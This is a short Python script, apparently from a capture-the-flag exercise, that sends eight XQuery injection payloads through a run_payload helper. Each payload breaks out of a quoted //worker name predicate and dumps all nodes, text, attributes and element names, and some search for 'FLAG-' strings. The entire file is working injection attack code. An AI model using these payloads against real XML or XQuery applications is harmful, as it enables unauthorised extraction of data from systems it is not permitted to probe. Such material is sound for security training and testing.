#!/usr/bin/env python3
from xquery_inject import run_payload


def main():
    payloads = {
        "all_workers_sequence": 'x"]/child::node(), //worker, //worker[@name="x',
        "all_elements_sequence": 'x"]/child::node(), //*, //worker[@name="x',
        "all_text_sequence": 'x"]/child::node(), //text(), //worker[@name="x',
        "all_attributes_constructed": 'x"]/child::node(), <attrs>{ for $a in //@* return <a name="{local-name($a)}" value="{string($a)}"/> }</attrs>, //worker[@name="x',
        "worker_names": 'x"]/child::node(), <names>{ for $w in //worker return <n>{string($w/@name)}</n> }</names>, //worker[@name="x',
        "element_names": 'x"]/child::node(), <names>{ for $e in //* return <n>{local-name($e)}</n> }</names>, //worker[@name="x',
        "flag_like_text": 'x"]/child::node(), <hits>{ for $t in //text()[contains(., "FLAG-")] return <t>{string($t)}</t> }</hits>, //worker[@name="x',
        "flag_like_attrs": 'x"]/child::node(), <hits>{ for $a in //@*[contains(., "FLAG-")] return <a>{string($a)}</a> }</hits>, //worker[@name="x',
    }
    for name, payload in payloads.items():
        run_payload(name, payload)


if __name__ == "__main__":
    main()
